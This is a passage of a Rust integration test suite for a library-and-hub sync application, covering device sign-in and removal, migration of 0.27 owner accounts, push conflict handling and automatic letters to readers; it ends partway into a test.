        (told.has_password, told.has_recovery),
        (Some(true), Some(true))
    );
    let changed = lib
        .post(
            "/profile/devices",
            &[
                ("action", "password"),
                ("current", PASSWORD),
                ("password", "another long phrase"),
                ("repeat", "another long phrase"),
            ],
        )
        .await;
    assert_eq!(
        changed.location(),
        "/profile?done=hub-password",
        "{}",
        changed.body
    );
    let acts = admin_acts(&lib);
    assert!(
        acts.iter()
            .filter(|a| a.starts_with("device_here_on"))
            .count()
            >= 2,
        "{acts:?}"
    );
    assert!(
        acts.iter().any(|a| a.starts_with("device_here_off")),
        "{acts:?}"
    );
}

/// A device token the hub refuses signs this computer out of that account only: the
/// person removed it from their phone; the library's token is untouched.
#[tokio::test]
async fn a_computer_removed_on_the_phone_is_signed_out_here() {
    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    let phone = lib.phone(&hub).await;
    let (computer, _) = lib.account().unwrap().device.unwrap();
    // An account without a password removes another device without one.
    let (status, body) = hub
        .api(
            Method::DELETE,
            &format!("devices/{computer}"),
            Some(&phone.token),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::NO_CONTENT, "{body}");
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let account = lib.account().unwrap();
    assert!(!account.on_this_computer && account.device.is_none() && account.personal.is_none());
    assert!(
        lib.hub_library().token.as_str().len() > 10,
        "the library stays on the hub"
    );
    assert!(
        admin_acts(&lib).contains(&"device_here_off: signed out on the hub".to_owned()),
        "{:?}",
        admin_acts(&lib)
    );
}

/// Without "This computer is my device" the library is put on the hub with no
/// account at all: nobody's key is on this computer.
#[tokio::test]
async fn a_library_registered_without_the_box_has_no_account() {
    let hub = TestHub::start().await;
    let lib = Lib::new(&hub.url, "Home");
    let reply = lib
        .post(
            "/settings/hub",
            &[
                ("action", "create"),
                ("handle", "home"),
                ("owner_name", "admin"),
                ("invite", &hub.invite()),
            ],
        )
        .await;
    assert_eq!(reply.location(), "/settings/hub?done=registering");
    lib.registration_done().await;
    let library = lib.hub_library();
    assert!(lib.account().is_none());
    let (status, body) = hub
        .api(Method::GET, "account", Some(library.token.as_str()), None)
        .await;
    assert_eq!(status, StatusCode::OK);
    assert!(
        body.get("owner").is_some() && body["owner"].is_null(),
        "{body}"
    );
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let page = lib.get("/profile/devices").await;
    assert_eq!(page.status, StatusCode::OK);
}

/// A library as 0.27 registered it, with the owner account and no device here, as
/// migration V26 leaves it: the library and its token.
async fn library_of_0_27(hub: &TestHub) -> (Lib, String) {
    let (status, created) = hub
        .api(
            Method::POST,
            "libraries",
            None,
            Some(serde_json::json!({
                "invite": hub.invite(),
                "handle": "home",
                "owner_name": "admin",
            })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{created}");
    assert!(created["device"].is_null(), "{created}");
    let lib = Lib::new(&hub.url, "Home");
    let token = created["token"].as_str().unwrap().to_owned();
    let owner: shelfgauge::hub::AccountId = created["owner"].as_str().unwrap().parse().unwrap();
    {
        let conn = lib.userdata.lock();
        shelfgauge::hub_client::store::save_library(
            &conn,
            &shelfgauge::hub_client::HubUrl::parse(&hub.url).unwrap(),
            created["library"].as_str().unwrap().parse().unwrap(),
            "home",
            &shelfgauge::hub::Secret::from_text(&token),
            &AccountKey::new([4; 32]),
            Some(&shelfgauge::hub_client::store::FirstAccount::test(
                ProfileId::FIRST,
                owner,
                AccountKey::new([5; 32]),
                "admin",
            )),
            0,
        )
        .unwrap();
        conn.execute_batch(
            "UPDATE hub_accounts SET device_id = NULL, device_token = NULL, hub_owner = 1",
        )
        .unwrap();
    }
    (lib, token)
}

/// A device of the owner account paired with the library's token, as a 0.27 phone.
async fn owner_device(hub: &TestHub, token: &str) -> (i64, String) {
    let (status, made) = hub
        .api(
            Method::POST,
            "pairings",
            Some(token),
            Some(serde_json::json!({ "payload": URL_SAFE_NO_PAD.encode([1u8; 64]) })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{made}");
    let (status, paired) = hub
        .api(
            Method::POST,
            "pair",
            None,
            Some(serde_json::json!({ "secret": made["secret"] })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{paired}");
    (
        paired["device"].as_i64().unwrap(),
        paired["token"].as_str().unwrap().to_owned(),
    )
}

/// An owner account at its device limit stays the owner's until a device goes, and
/// its sync goes on meanwhile; a release the hub did not take is sent again.
#[tokio::test]
async fn the_owner_of_0_27_moves_when_it_can_and_syncs_meanwhile() {
    let hub = TestHub::start_with(|c| c.quotas.max_devices = 1).await;
    let (lib, token) = library_of_0_27(&hub).await;
    let (phone, _) = owner_device(&hub, &token).await;
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let account = lib.account().unwrap();
    assert!(account.hub_owner && account.device.is_none());
    assert!(
        account.synced_at.is_some() && account.sync_error.is_none(),
        "{account:?}"
    );
    // The phone goes: the next round moves the owner.
    let (status, _) = hub
        .api(
            Method::DELETE,
            &format!("library/owner/devices/{phone}"),
            Some(&token),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::NO_CONTENT);
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let account = lib.account().unwrap();
    assert!(!account.hub_owner && account.device.is_some());

    // A device stored here while the hub still knows an owner (the release failed):
    // the next round releases it.
    let hub = TestHub::start().await;
    let (lib, token) = library_of_0_27(&hub).await;
    let (device, device_token) = owner_device(&hub, &token).await;
    let owner = lib.account().unwrap().account.unwrap();
    shelfgauge::hub_client::store::set_device_here(
        &lib.userdata.lock(),
        ProfileId::FIRST,
        &shelfgauge::hub_client::SignedIn {
            account: owner,
            device,
            token: shelfgauge::hub::Secret::from_text(&device_token),
        },
    )
    .unwrap();
    assert!(lib.account().unwrap().hub_owner);
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    assert!(!lib.account().unwrap().hub_owner);
    let (_, body) = hub.api(Method::GET, "account", Some(&token), None).await;
    assert!(body["owner"].is_null(), "{body}");
}

/// A library of 0.27 keeps an owner account on the hub, read with the library's
/// token: its next round pairs this computer as a device of it and the hub makes it
/// an ordinary account.
#[tokio::test]
async fn a_librarys_owner_account_of_0_27_becomes_a_device_here() {
    let hub = TestHub::start().await;
    let (lib, token) = library_of_0_27(&hub).await;
    let page = lib.get("/profile/devices").await;
    assert!(
        page.body
            .contains("becomes one of your devices with the next sync"),
        "{}",
        page.body
    );
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let account = lib.account().unwrap();
    assert!(account.device.is_some() && !account.hub_owner && account.on_this_computer);
    let (_, body) = hub.api(Method::GET, "account", Some(&token), None).await;
    assert!(body.get("owner").is_some(), "{body}");
    assert!(
        body["owner"].is_null(),
        "the hub has no owner account any more: {body}"
    );
    // The person's phone pairs through this computer's device now.
    let phone = lib.phone(&hub).await;
    assert_eq!(phone.key, AccountKey::new([5; 32]));
    // A second release changes nothing (a round cut short repeats it).
    let (status, _) = hub
        .api(Method::POST, "library/owner/release", Some(&token), None)
        .await;
    assert_eq!(status, StatusCode::NO_CONTENT);
}

/// The computer removed on the phone right after a round (its keep-alive done for
/// hours): Phone and devices notices at once and offers to sign in again, and a
/// pairing link from the phone signs the computer in (found by `admins_smoke.mjs`).
#[tokio::test]
async fn phone_and_devices_notices_the_computer_removed_at_once() {
    let hub = TestHub::start().await;
    let lib = Lib::registered(&hub).await;
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let phone = lib.phone(&hub).await;
    let (computer, _) = lib.account().unwrap().device.unwrap();
    let (status, _) = hub
        .api(
            Method::DELETE,
            &format!("devices/{computer}"),
            Some(&phone.token),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::NO_CONTENT);
    // The round's keep-alive waits for hours: the round alone does not notice.
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let page = lib.get("/profile/devices").await;
    assert!(
        page.body.contains("Sign in to the hub on this computer"),
        "{}",
        page.body
    );
    let account = lib.account().unwrap();
    assert!(!account.on_this_computer && account.device.is_none() && account.personal.is_none());
    // Add a device on the phone: its link signs the computer in again.
    let (status, made) = hub
        .api(
            Method::POST,
            "pairings",
            Some(&phone.token),
            Some(serde_json::json!({
                "payload": URL_SAFE_NO_PAD.encode(keys::seal_slots(
                    &AccountKey::new([7; 32]),
                    keys::PAIRING_KIND,
                    &keys::slots(&phone.key, phone.personal.as_ref()),
                ).unwrap()),
            })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{made}");
    let link = format!(
        "{}/pair#{}.{}",
        hub.url,
        made["secret"].as_str().unwrap(),
        AccountKey::new([7; 32]).to_text()
    );
    let signed = lib
        .post(
            "/profile/devices",
            &[("action", "here_link"), ("link", link.as_str())],
        )
        .await;
    assert_eq!(
        signed.location(),
        "/profile/devices?done=here",
        "{}",
        signed.body
    );
    let again = lib.account().unwrap();
    assert!(again.on_this_computer && again.device.is_some());
    assert_eq!(again.personal, phone.personal);
}

// ---- A late push (V3 Phase 53.6) --------------------------------------------------

/// Pushes the first profile's outbox once, without a pull (the worker between its
/// full rounds).
async fn push_only(lib: &Lib) -> shelfgauge::hub_client::sync::Pushed {
    use shelfgauge::hub_client::{HubClient, sync};
    let (library, account) = (lib.hub_library(), lib.account().unwrap());
    let userdata = lib.userdata.clone();
    tokio::task::spawn_blocking(move || {
        let client = HubClient::new(library.hub_url.clone());
        let target = sync::Target::of(&library, &account).unwrap();
        sync::push(&userdata, target, &account, &client).unwrap()
    })
    .await
    .unwrap()
}

/// Sets the note of annotation `id` in the library at time `at`.
fn edit(lib: &Lib, id: &str, text: &str, at: i64) {
    lib.sql(&format!(
        "UPDATE annotations SET note = '{text}', updated_at = {at} WHERE id = '{id}'"
    ));
}

/// The same on the phone, pushed at once.
async fn edit_on(phone: &common::hub::Phone, hub: &TestHub, id: &str, text: &str, at: i64) {
    let mut mark = phone.record(hub, "annotation", id).await;
    mark["note"] = serde_json::json!(text);
    mark["updated_at"] = serde_json::json!(at);
    phone.push(hub, "annotation", id, Some(mark)).await;
}

#[tokio::test]
async fn saves_in_a_row_are_pushed_without_a_pull() {
    let (hub, lib, phone, _book, mark) = with_phone().await;
    let t = shelfgauge::annotations::now();
    lib.sync().await;
    for n in 1..=3 {
        edit(&lib, &mark, &format!("edit {n}"), t + n);
        let pushed = push_only(&lib).await;
        assert_eq!((pushed.sent, pushed.refused), (1, 0), "edit {n}");
        assert_eq!(
            lib.account().unwrap().last_seq,
            hub_seq(&hub, &phone.token).await,
            "the cursor passes its own push"
        );
    }
    assert_eq!(
        phone.record(&hub, "annotation", &mark).await["note"],
        "edit 3"
    );
}

#[tokio::test]
async fn a_late_push_of_the_library_leaves_the_newer_note_on_the_hub() {
    let (hub, lib, phone, book, mark) = with_phone().await;
    let t = shelfgauge::annotations::now();
    lib.sync().await;
    edit_on(&phone, &hub, &mark, "newer, from the phone", t + 50).await;
    // Made here before it, pushed after it, with a new bookmark.
    edit(&lib, &mark, "older, from home", t + 10);
    let other = lib.bookmark(book, "b3").await;
    let pushed = push_only(&lib).await;
    assert_eq!((pushed.sent, pushed.refused), (1, 1), "the other one goes");
    assert_eq!(lib.outbox(), 1, "the refused one waits");
    phone.record(&hub, "annotation", &other).await;
    let on_hub = phone.record(&hub, "annotation", &mark).await;
    assert_eq!(on_hub["note"], "newer, from the phone");
    lib.sync().await;
    assert_eq!(
        note(&lib, &mark).0.as_deref(),
        Some("newer, from the phone")
    );
    assert_eq!(lib.outbox(), 0);

    // Ours newer than one not seen yet: refused, merged and pushed in one sync.
    edit_on(&phone, &hub, &mark, "second, from the phone", t + 60).await;
    edit(&lib, &mark, "third, from home", t + 70);
    assert_eq!(push_only(&lib).await.refused, 1);
    lib.sync().await;
    let on_hub = phone.record(&hub, "annotation", &mark).await;
    assert_eq!(on_hub["note"], "third, from home");
    assert_eq!(note(&lib, &mark).0.as_deref(), Some("third, from home"));
    assert_eq!(lib.outbox(), 0);
}

#[tokio::test]
async fn the_cursor_never_passes_another_devices_change() {
    let (hub, lib, phone, book, mark) = with_phone().await;
    let t = shelfgauge::annotations::now();
    lib.sync().await;
    let other = lib.bookmark(book, "b3").await;
    assert_eq!(push_only(&lib).await.refused, 0);
    let seen = lib.account().unwrap().last_seq;
    // Between two pushes of the library.
    edit_on(&phone, &hub, &mark, "from the phone", t + 50).await;
    edit(&lib, &other, "a note here", t + 60);
    assert_eq!(push_only(&lib).await.refused, 0, "another record");
    assert_eq!(lib.account().unwrap().last_seq, seen, "a gap: pull first");
    // Its own newer version is above the cursor now: refused once, then pushed.
    edit(&lib, &other, "a second note here", t + 70);
    assert_eq!(push_only(&lib).await.refused, 1);
    lib.sync().await;
    assert_eq!(note(&lib, &mark).0.as_deref(), Some("from the phone"));
    assert_eq!(
        phone.record(&hub, "annotation", &other).await["note"],
        "a second note here"
    );
    assert_eq!(lib.outbox(), 0);
}

#[tokio::test]
async fn a_push_whose_answer_was_lost_goes_through_at_the_next_sync() {
    let (hub, lib, phone, _book, mark) = with_phone().await;
    lib.sync().await;
    let seen = lib.account().unwrap().last_seq;
    edit(&lib, &mark, "kept", shelfgauge::annotations::now() + 5);
    assert_eq!(push_only(&lib).await.sent, 1);
    // As if the answer had not arrived: still queued, the cursor where it was.
    lib.sql(&format!(
        "UPDATE hub_accounts SET last_seq = {seen};
         INSERT INTO hub_outbox (profile_id, kind, key) VALUES (1, 'annotation', '{mark}')"
    ));
    lib.sync().await;
    assert_eq!(lib.outbox(), 0);
    assert_eq!(
        phone.record(&hub, "annotation", &mark).await["note"],
        "kept"
    );
}

/// A book taken off the shelf while the phone's newer note is not here yet: the note
/// is merged into the library first, then the marks go from the hub.
#[tokio::test]
async fn a_removal_keeps_the_phones_newer_note_in_the_library() {
    let (hub, lib, phone, book, mark) = with_phone().await;
    lib.sync().await;
    let t = shelfgauge::annotations::now();
    edit_on(&phone, &hub, &mark, "from the phone", t + 50).await;
    assert_eq!(lib.shelf_action(book, "remove").await, "removed");
    assert_eq!(note(&lib, &mark), (Some("from the phone".into()), None));
    assert!(lib.shelf().is_empty());
    assert_eq!(lib.outbox(), 0);
    let records = hub.records(&phone.token).await;
    assert!(
        (records.iter())
            .filter(|(kind, ..)| kind == "p" || kind == "delivery")
            .all(|(_, _, data)| data.is_none()),
        "all deleted on the hub"
    );
}

/// The personal records pulled while nobody's key was here were never opened: after
/// the sign-in they are, before anything here may replace them.
#[tokio::test]
async fn a_computer_signed_in_again_replaces_nothing_it_has_not_opened() {
    const PASSWORD: &str = "correct horse battery";
    let (hub, lib, phone, _book, mark) = with_phone().await;
    let t = shelfgauge::annotations::now();
    lib.sync().await;
    let form = [
        ("action", "password"),
        ("password", PASSWORD),
        ("repeat", PASSWORD),
    ];
    lib.post("/profile/devices", &form).await;
    lib.post("/profile/devices", &[("action", "leave")]).await;
    edit_on(&phone, &hub, &mark, "from the phone", t + 50).await;
    edit(&lib, &mark, "from home", t + 10);
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    assert_eq!(
        note(&lib, &mark).0.as_deref(),
        Some("from home"),
        "not opened"
    );
    let form = [("action", "here"), ("password", PASSWORD)];
    let signed = lib.post("/profile/devices", &form).await;
    assert_eq!(signed.location(), "/profile/devices?done=here");
    assert!(push_only(&lib).await.refused >= 1);
    assert_eq!(
        phone.record(&hub, "annotation", &mark).await["note"],
        "from the phone"
    );
    lib.sync().await;
    assert_eq!(note(&lib, &mark).0.as_deref(), Some("from the phone"));
    assert_eq!(lib.outbox(), 0);
}

/// A hub that refuses every annotation each time: the push ends, more refused entries
/// than a batch hold up nothing after them, and a sync pushes three times at most.
#[tokio::test]
async fn records_refused_every_time_end_the_round_and_hold_up_no_others() {
    use axum::response::IntoResponse;
    let (hub, lib, _phone, _book, mark) = with_phone().await;
    lib.sync().await;
    lib.sql(&format!(
        "CREATE TEMP TABLE copies AS
             WITH RECURSIVE n(i) AS (SELECT 1 UNION ALL SELECT i + 1 FROM n WHERE i < 250)
             SELECT i, a.* FROM n, annotations a WHERE a.id = '{mark}';
         UPDATE copies SET id = printf('%08x-2fa1-11d2-883f-0016d3cca427', i);
         ALTER TABLE copies DROP COLUMN i;
         INSERT INTO annotations SELECT * FROM copies;
         INSERT OR IGNORE INTO hub_outbox (profile_id, kind, key)
             SELECT 1, 'shelf_item', book_key FROM hub_shelf;"
    ));
    assert_eq!(lib.outbox(), 251);
    let pushes = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let counted = Arc::clone(&pushes);
    let app = axum::Router::new().fallback(move |req: axum::extract::Request| {
        let counted = Arc::clone(&counted);
        async move {
            let path = req.uri().path().to_owned();
            if req.method() == Method::POST && path == "/api/sync" {
                let body = axum::body::to_bytes(req.into_body(), usize::MAX)
                    .await
                    .unwrap();
                let body: serde_json::Value = serde_json::from_slice(&body).unwrap();
                counted.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
                let seqs: Vec<Option<i64>> = (body["records"].as_array().unwrap().iter())
                    .map(|r| (r["kind"] != "p").then_some(9000))
                    .collect();
                return axum::Json(serde_json::json!({ "seqs": seqs, "seq": null }))
                    .into_response();
            }
            if path == "/api/sync" {
                let page = serde_json::json!({ "records": [], "seq": 1, "more": false });
                return axum::Json(page).into_response();
            }
            if path == "/api/pub" {
                return axum::Json(serde_json::json!({ "publications": [] })).into_response();
            }
            StatusCode::NOT_FOUND.into_response()
        }
    });
    let port = serve(app).await;
    point_at(&lib, &format!("http://127.0.0.1:{port}"));
    let pushed = push_only(&lib).await;
    assert_eq!((pushed.sent, pushed.refused), (1, 250));
    assert_eq!(lib.outbox(), 250, "the delivery went");
    let once = pushes.swap(0, std::sync::atomic::Ordering::SeqCst);
    lib.sync().await;
    let sync = pushes.load(std::sync::atomic::Ordering::SeqCst);
    assert!(
        sync <= once * 3,
        "{sync} pushes in a sync, {once} in a push"
    );
    assert_eq!(lib.outbox(), 250, "they wait for the next sync");
    // The real hub takes them.
    point_at(&lib, &hub.url);
    lib.sync().await;
    assert_eq!(lib.outbox(), 0);
}

/// Puts the mail key made of `personal` for the device `token`.
async fn put_mail_key(hub: &TestHub, token: &str, personal: &[u8; 32]) {
    let public = shelfgauge_core::mail::mail_key(personal).public();
    let (status, json) = hub
        .api(
            Method::PUT,
            "mail/key",
            Some(token),
            Some(serde_json::json!({
                "generation": 1, "public": URL_SAFE_NO_PAD.encode(public),
            })),
        )
        .await;
    assert_eq!(status, StatusCode::NO_CONTENT, "{json}");
}

/// The letters delivered to `asker` from `library`, opened with the key of `personal`.
async fn letters_to(
    hub: &TestHub,
    asker: &Asker,
    personal: &[u8; 32],
    library: &shelfgauge::hub::AccountId,
) -> Vec<shelfgauge_core::mail::Letter> {
    use shelfgauge_core::mail::{Envelope, mail_key, open};
    let (_, synced) = hub.api(Method::GET, "sync", Some(&asker.token), None).await;
    let bytes = |v: &serde_json::Value| URL_SAFE_NO_PAD.decode(v.as_str().unwrap()).unwrap();
    (synced["records"].as_array().unwrap().iter())
        .filter(|r| r["kind"] == "mail" && !r["data"].is_null())
        .map(|r| {
            let stamp = &r["stamp"];
            assert_eq!(stamp["kind"], "library");
            open(
                &mail_key(personal),
                &bytes(&stamp["public"]).try_into().unwrap(),
                &Envelope {
                    sender: library.as_bytes(),
                    recipient: asker.account.as_bytes(),
                },
                stamp["letter"].as_str().unwrap(),
                &bytes(&r["data"]),
            )
            .unwrap()
        })
        .collect()
}

/// Automatic letters (V3 Phase 55): each event writes one, from the admin's template,
/// marked automatic, to a person who never wrote a letter; **Declined** and **Access
/// removed** arrive although the library's right to write ends with them; a template
/// switched off sends nothing and the answer still arrives; a person without any tie to
/// the library gets nothing through the hub.
#[tokio::test]
async fn automatic_letters_follow_the_events() {
    use shelfgauge::hub_client::access::{self, Decision};
    use shelfgauge::hub_client::letters;
    use shelfgauge_core::access::{DECLINED, open_answer};

    let hub = TestHub::start_with(|c| {
        c.libraries.probation_days = 0;
        c.lending.outsiders = true;
        c.lending.book_requests_per_day = 5;
    })
    .await;
    let lib = showcase_library(&hub).await;
    let library = lib.hub_library().library_id;
    let round = async || assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let post = async |path: &str, form: &[(&str, &str)]| {
        let reply = lib.post(path, form).await;
        assert_eq!(reply.status, StatusCode::SEE_OTHER, "{}", reply.body);
        reply.location().to_owned()
    };
    round().await;
    open_folder(&lib, "sf", true).await;
    post(
        "/settings/hub",
        &[("action", "mode"), ("mode", "on_request")],
    )
    .await;
    post(
        "/showcase",
        &[("path", "closed"), ("open", "1"), ("scope", "audience")],
    )
    .await;
    round().await;
    let personal = [9u8; 32];
    let (olga_token, olga_account) = outsider(&hub, "brothers", "olga").await;
    put_mail_key(&hub, &olga_token, &personal).await;
    let olga = Asker::new(&olga_token, olga_account, "o1");
    let account = olga_account.to_string();

    // Request received: the admin's text; the name is never read as a placeholder.
    let saved = post(
        "/settings/auto-letters",
        &[
            ("action", "save"),
            ("event", "request-received"),
            ("enabled", "on"),
            ("text", "Hi {name}, {address} got it."),
        ],
    )
    .await;
    assert!(saved.starts_with("/settings/auto-letters?done=saved"));
    assert_eq!(olga.ask(&hub, &library, "{admin}").await.0, StatusCode::OK);
    round().await;
    round().await;
    let got = letters_to(&hub, &olga, &personal, &library).await;
    assert_eq!(got.len(), 1, "once, however many rounds");
    assert!(
        got[0].text.starts_with("Hi {admin}, home@"),
        "{}",
        got[0].text
    );
    assert!(got[0].auto && !got[0].by_person && got[0].reply_to.is_none());

    // Tell us more: the request keeps waiting; asked once.
    let page = lib.get("/dashboard/readers").await.body;
    assert!(page.contains("value=\"tell-more\""), "{page}");
    let ask = [("action", "tell-more"), ("request", "o1")];
    assert_eq!(
        post("/dashboard/readers", &ask).await,
        "/dashboard/readers?done=asked-more"
    );
    assert!(
        !(lib.get("/dashboard/readers").await.body).contains("value=\"tell-more\""),
        "asked already"
    );
    assert_eq!(
        lib.post("/dashboard/readers", &ask).await.status,
        StatusCode::NOT_FOUND
    );
    round().await;
    let now = shelfgauge::annotations::now;
    assert_eq!(
        access::waiting(&lib.userdata.lock(), now()).unwrap().len(),
        1
    );
    assert_eq!(letters_to(&hub, &olga, &personal, &library).await.len(), 2);

    // Access granted.
    assert!(access::decide(&lib.userdata.lock(), "o1", Decision::Allow).unwrap());
    round().await;
    let got = letters_to(&hub, &olga, &personal, &library).await;
    assert_eq!(got.len(), 3);
    assert!(got.iter().any(|l| l.text.contains("Welcome!")));

    // Cannot share with the reason, the title of a book shown now; then Book sent.
    round().await;
    let grant = open_answer(
        &olga.one_time,
        &olga.binding(&library),
        &olga.inbox(&hub).await[0],
    )
    .unwrap()
    .grant
    .unwrap();
    let (_, _, entries) = read_audience(&hub, &library, &grant.read_token, &grant.audience).await;
    let alpha = entries[0].id.to_string();
    assert_eq!(
        olga.ask_book(&hub, &library, &alpha, "b1").await.0,
        StatusCode::OK
    );
    round().await;
    let got = letters_to(&hub, &olga, &personal, &library).await;
    assert_eq!(got.len(), 4);
    assert!(
        (got.iter()).any(|l| l
            .text
            .contains("cannot share “Alpha”: it does not share books now")),
        "{got:?}"
    );
    post("/settings/hub", &[("action", "sharing"), ("enabled", "on")]).await;
    assert_eq!(
        olga.ask_book(&hub, &library, &alpha, "b2").await.0,
        StatusCode::OK
    );
    round().await;
    let got = letters_to(&hub, &olga, &personal, &library).await;
    assert_eq!(got.len(), 5);
    assert!(got.iter().any(|l| l.text.contains("sent you “Alpha”")));
    // A book no longer shown is not named.
    assert_eq!(
        (olga.ask_book(&hub, &library, &"0".repeat(32), "b3").await).0,
        StatusCode::OK
    );
    round().await;
    let got = letters_to(&hub, &olga, &personal, &library).await;
    assert!(
        (got.iter()).any(|l| l.text.contains("cannot share the book you asked for:")),
        "{got:?}"
    );
    assert_eq!(got.len(), 6);

    // Break and Closing: only confirmed, with a day to come, once per day named.
    let send = |event: &'static str, rest: &[(&'static str, &'static str)]| {
        let mut form = vec![("action", "send"), ("event", event)];
        form.extend_from_slice(rest);
        form
    };
    let until = ("until", "2999-12-10");
    for (form, query) in [
        (send("break", &[until]), "error=confirm"),
        (send("break", &[("confirm", "on")]), "error=date"),
        (
            send("break", &[("confirm", "on"), ("until", "2020-01-01")]),
            "error=date",
        ),
        (
            send("break", &[("confirm", "on"), until]),
            "done=sent&sent=1",
        ),
        (
            send("break", &[("confirm", "on"), until]),
            "done=sent&sent=0",
        ),
        // An emptied text writes nothing and does not use the day up.
        (
            vec![("action", "save"), ("event", "closing"), ("text", " ")],
            "done=saved",
        ),
        (send("closing", &[("confirm", "on")]), "done=sent&sent=0"),
        (
            vec![("action", "restore"), ("event", "closing")],
            "done=restored",
        ),
        (send("closing", &[("confirm", "on")]), "done=sent&sent=1"),
    ] {
        let to = post("/settings/auto-letters", &form).await;
        assert!(
            to.contains(&format!("?{query}#")),
            "{to} instead of {query}"
        );
    }
    round().await;
    let got = letters_to(&hub, &olga, &personal, &library).await;
    assert_eq!(got.len(), 8);
    assert!(
        got.iter()
            .any(|l| l.text.contains("until 10 December 2999"))
    );
    assert!(got.iter().any(|l| l.text.contains("is closing")));

    // The library's Sent shows them apart; they answer no letter, nor allow a reply.
    let page = lib.get("/dashboard/letters?show=automatic").await.body;
    assert!(
        page.contains("Automatic <span class=\"count\">1</span>"),
        "{page}"
    );
    let page = lib
        .get(&format!("/dashboard/letters?with={olga_account}"))
        .await
        .body;
    assert!(
        page.contains("automatic letter: ") && !page.contains("id=\"reply\""),
        "{page}"
    );
    let conversations = letters::conversations(&lib.userdata.lock(), 30, now()).unwrap();
    assert_eq!(conversations.len(), 1);
    assert_eq!(conversations[0].name, "{admin}");
    assert!(!conversations[0].may_reply);

    // Access removed: off by default; switched on, it arrives before the token goes.
    post(
        "/settings/auto-letters",
        &[
            ("action", "save"),
            ("event", "removed"),
            ("enabled", "on"),
            ("text", "Ended."),
        ],
    )
    .await;
    assert!(access::remove_access(&lib.userdata.lock(), &olga_account).unwrap());
    round().await;
    assert!(access::grants(&lib.userdata.lock()).unwrap().is_empty());
    let got = letters_to(&hub, &olga, &personal, &library).await;
    assert_eq!(got.len(), 9);
    assert!(got.iter().any(|l| l.text == "Ended."));

    // Declined arrives too, though the library may write no more after it.
    let olga2 = Asker::new(&olga_token, olga_account, "o2");
    assert_eq!(olga2.ask(&hub, &library, "Olga").await.0, StatusCode::OK);
    round().await;
    assert!(access::decide(&lib.userdata.lock(), "o2", Decision::Decline).unwrap());
    round().await;
    let got = letters_to(&hub, &olga, &personal, &library).await;
    assert_eq!(got.len(), 11, "received and declined");
    assert!(got.iter().any(|l| l.text.contains("cannot give you")));
    let refused: i64 = lib.value("SELECT count(*) FROM hub_letters WHERE error IS NOT NULL");
    assert_eq!(refused, 0);

    // Switched off: no letter, the answer still arrives. A block writes none either.
    for event in ["request-received", "declined"] {
        post(
            "/settings/auto-letters",
            &[("action", "save"), ("event", event), ("text", "Off.")],
        )
        .await;
    }
    let olga3 = Asker::new(&olga_token, olga_account, "o3");
    assert_eq!(olga3.ask(&hub, &library, "Olga").await.0, StatusCode::OK);
    round().await;
    assert!(access::decide(&lib.userdata.lock(), "o3", Decision::Decline).unwrap());
    round().await;
    assert!(olga3.inbox(&hub).await.iter().any(|d| {
        open_answer(&olga3.one_time, &olga3.binding(&library), d)
            .is_ok_and(|a| a.answer == DECLINED)
    }));
    assert_eq!(letters_to(&hub, &olga, &personal, &library).await.len(), 11);
    post(
        "/settings/auto-letters",
        &[("action", "restore"), ("event", "declined")],
    )
    .await;
    let on = [("action", "save"), ("event", "declined"), ("enabled", "on")];
    post(
        "/settings/auto-letters",
        &[on[0], on[1], on[2], ("text", "No.")],
    )
    .await;
    let olga4 = Asker::new(&olga_token, olga_account, "o4");
    assert_eq!(olga4.ask(&hub, &library, "Olga").await.0, StatusCode::OK);
    round().await;
    assert!(access::decide(&lib.userdata.lock(), "o4", Decision::Block).unwrap());
    round().await;
    assert_eq!(letters_to(&hub, &olga, &personal, &library).await.len(), 11);

    // No tie to the library any more: the hub gives no key and takes no letter.
    let token = lib.hub_library().token.as_str().to_owned();
    let (status, _) = hub
        .api(
            Method::GET,
            &format!("library/mail/key/{account}"),
            Some(&token),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::NOT_FOUND);
    let letter = serde_json::json!({
        "to": account, "id": "x1", "generation": 1, "from_generation": 1,
        "data": URL_SAFE_NO_PAD.encode([0u8; 64]),
    });
    for (bearer, code) in [(&token, "no_reply_allowance"), (&olga_token, "forbidden")] {
        let (status, json) = hub
            .api(
                Method::POST,
                "library/mail/auto",
                Some(bearer),
                Some(letter.clone()),
            )
            .await;
        assert_eq!(status, StatusCode::FORBIDDEN, "{json}");
        assert_eq!(json["error"], code, "{json}");
    }

    // The editor refuses a placeholder the letter may not have (S7) and keeps the text.
    let refused = lib
        .post(
            "/settings/auto-letters",
            &[
                ("action", "save"),
                ("event", "tell-more"),
                ("enabled", "on"),
                ("text", "We are on {window}."),
            ],
        )
        .await;
    assert_eq!(refused.status, StatusCode::UNPROCESSABLE_ENTITY);
    assert!(refused.body.contains("We are on {window}."));
    assert!(refused.body.contains("cannot be used in this text"));
}

/// No loops (V3 Phase 55): an automatic letter that reaches a library, from another
/// library's program or a person posing as one, is kept like any letter and nothing is
/// ever written back by itself.
#[tokio::test]
async fn an_automatic_letter_is_never_answered_automatically() {
    use shelfgauge::hub_client::letters;
    use shelfgauge_core::mail::{Envelope, From, Letter, mail_key, seal};

    let hub = TestHub::start_with(|c| c.libraries.probation_days = 0).await;
    let lib = Lib::registered(&hub).await;
    shelfgauge::hub_client::library_keys::set_card_mode(&lib.userdata.lock(), true).unwrap();
    assert!(shelfgauge::web::hub_sync::round_once(&lib.state).await);
    let library = lib.hub_library().library_id;
    let personal = [9u8; 32];
